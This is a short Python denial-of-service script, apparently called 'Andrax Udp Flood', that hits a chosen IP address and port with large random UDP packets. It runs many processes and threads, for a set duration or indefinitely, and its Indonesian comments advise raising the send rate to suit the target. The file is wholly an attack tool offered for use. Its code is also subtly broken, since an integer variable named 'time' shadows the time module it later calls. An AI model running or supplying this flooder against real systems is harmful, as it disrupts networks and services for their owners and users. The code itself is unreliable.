import socket
import random
import sys
import time
from multiprocessing import Process

if len(sys.argv) < 4:
    sys.exit('[®] Andrax Udp Flood Usage: python3 udp.py <IP> <port(0=random)> <time(0=forever/selamanya)>')

ip = sys.argv[1]
port = int(sys.argv[2])
time = int(sys.argv[3])
packet_size = 65000
rps = 40# kurang keras tambahin 0 aja/seting sesuai target lu, jangan 9999 jir
th = 32 # th

def flood():
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 10485760)
    payload = random._urandom(packet_size)
    rand_port = (port == 0)
    end_time = time.time() + time if time > 0 else None

    while True:
        if end_time and time.time() > end_time:
            break
        target_port = random.randint(1, 65535) if rand_port else port
        sock.sendto(payload, (ip, target_port))

def start_threads():
    import threading
    threads = []
    for _ in range(th):
        t = threading.Thread(target=flood)
        t.start()
        threads.append(t)
    for t in threads:
        t.join()

if __name__ == '__main__':
    processes = []
    for _ in range(rps):
        p = Process(target=start_threads)
        p.start()
        processes.append(p)
    for p in processes:
        p.join()
